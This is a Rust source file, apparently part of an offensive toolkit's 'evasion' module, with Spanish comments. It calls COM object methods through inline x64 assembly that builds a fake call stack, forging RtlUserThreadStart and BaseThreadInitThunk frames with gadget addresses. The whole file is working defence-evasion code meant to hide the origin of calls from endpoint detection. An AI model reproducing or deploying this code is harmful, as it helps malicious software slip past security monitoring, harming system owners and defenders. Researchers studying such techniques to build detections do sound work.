use crate::techniques::evasion::stack_spoofing::call_stack_spoofing::*;
use std::arch::asm;
use std::ffi::c_void;

/* IMPLEMENTACION DE CALL PARA METODOS COM USER MODE CON CALL STACK SPOOFING - Lucas Calzada */


// funcion que recorre la vtable de funciones de un objeto com y devuelve la dir de la funcion a llamar
pub fn resolve_com_method(com_ptr: *mut c_void, vtable_index: usize) -> Result<*const u8, String> {
    if com_ptr.is_null() {
        return Err("[!] La interfaz com es null".to_string());
    }

    unsafe {
        let vtable = *(com_ptr as *const *const *const u8);
        if vtable.is_null() {
            return Err("[!] El puntero a la vtable de COM es null".to_string());
        }

        let method_ptr = *vtable.add(vtable_index);
        if method_ptr.is_null() {
            return Err(format!(
                "[!] El método COM en el índice {} es null",
                vtable_index
            ));
        }

        Ok(method_ptr)
    }
}

#[cfg(target_arch = "x86_64")]
pub fn user_mode_call_com_with_spoof(
    com_ptr: *mut c_void, // puntero a al objeto COM concreto (creado por co_create_instance)
    vtable_index: usize, // indice de la funcion a llamar dentro del objeto COM
    a1: usize,
    a2: usize,
    a3: usize,
    a4: usize,
    a5: usize,
    a6: usize,
    a7: usize,
) -> Result<usize, String> {
    let address_method = resolve_com_method(com_ptr, vtable_index)?;

    let mut spoof_data = match prepare_spoof_data() {
        Ok(data) => data,
        Err(e) => return Err(format!("[!] Error al preparar los datos de spoofing: {}", e)),
    };

    // En COM, rcx es com_ptr, por lo que a1..a3 van en rdx, r8, r9
    // y a4..a7 ocupan los 4 slots de pila 

    //en cristiano: todo se mueve a la derecha y se soporta un arg menos
    spoof_data.a5 = a4;
    spoof_data.a6 = a5;
    spoof_data.a7 = a6;
    spoof_data.a8 = a7;
    let spoof_ptr = &spoof_data as *const SpoofData;
    let this_ptr = com_ptr as usize;
    let mut status: usize;

    macro_rules! execute_com_call_with_spoof {
        ($save_rsp:expr, $restore_rsp:expr, $anchor_lea:expr, $save_reg_name:tt, $anchor_reg_name:tt) => {
            asm!(
                $save_rsp,

                "mov r11, [{spoof_ptr_reg} + 0x00]",
                "sub rsp, r11",

                "mov r10, [{spoof_ptr_reg} + 0x50]",
                "mov [rsp + 0x28], r10", // a4 (5to arg ABI)

                "mov r10, [{spoof_ptr_reg} + 0x58]",
                "mov [rsp + 0x30], r10", // a5 (6to arg ABI)

                "mov r10, [{spoof_ptr_reg} + 0x60]",
                "mov [rsp + 0x38], r10", // a6 (7mo arg ABI)

                "mov r10, [{spoof_ptr_reg} + 0x68]",
                "mov [rsp + 0x40], r10", // a7 (8vo arg ABI)

                // RtlUserThreadStart
                "mov r10, [{spoof_ptr_reg} + 0x08]",
                "mov r11, [{spoof_ptr_reg} + 0x10]",
                "mov [rsp + r10], r11",

                "mov r10, [{spoof_ptr_reg} + 0x48]",
                "mov qword ptr [rsp + r10], 0",

                // BaseThreadInitThunk
                "mov r10, [{spoof_ptr_reg} + 0x18]",
                "mov r11, [{spoof_ptr_reg} + 0x20]",
                "mov [rsp + r10], r11",

                // gadget 1
                "mov r10, [{spoof_ptr_reg} + 0x28]",
                "mov r11, [{spoof_ptr_reg} + 0x30]",
                "mov [rsp + r10], r11",

                // gadget 2
                "mov r10, [{spoof_ptr_reg} + 0x38]",
                "mov r11, [{spoof_ptr_reg} + 0x40]",
                "mov [rsp + r10], r11",

                $anchor_lea,

                "jmp {method_address}",

                "2:",
                "nop",
                $restore_rsp,

                method_address = in(reg) address_method,
                spoof_ptr_reg = in(reg) spoof_ptr,
                inout("rcx") this_ptr => _,
                inout("rdx") a1 => _,
                inout("r8") a2 => _,
                inout("r9") a3 => _,
                out("r10") _,
                out("r11") _,
                lateout("rax") status,
                out($save_reg_name) _,
                out($anchor_reg_name) _,
                clobber_abi("win64")
            )
        };
    }

    unsafe {
        match spoof_data.anchor_register {
            Reg::Rdi => {
                execute_com_call_with_spoof!(
                    "mov r12, rsp",
                    "mov rsp, r12",
                    "lea rdi, [rip + 2f]",
                    "r12",
                    "rdi"
                )
            }
            Reg::Rsi => {
                execute_com_call_with_spoof!(
                    "mov r12, rsp",
                    "mov rsp, r12",
                    "lea rsi, [rip + 2f]",
                    "r12",
                    "rsi"
                )
            }
            Reg::R15 => {
                execute_com_call_with_spoof!(
                    "mov r12, rsp",
                    "mov rsp, r12",
                    "lea r15, [rip + 2f]",
                    "r12",
                    "r15"
                )
            }
            Reg::R12 => {
                execute_com_call_with_spoof!(
                    "mov rdi, rsp",
                    "mov rsp, rdi",
                    "lea r12, [rip + 2f]",
                    "rdi",
                    "r12"
                )
            }
        }
    }

    Ok(status)
}
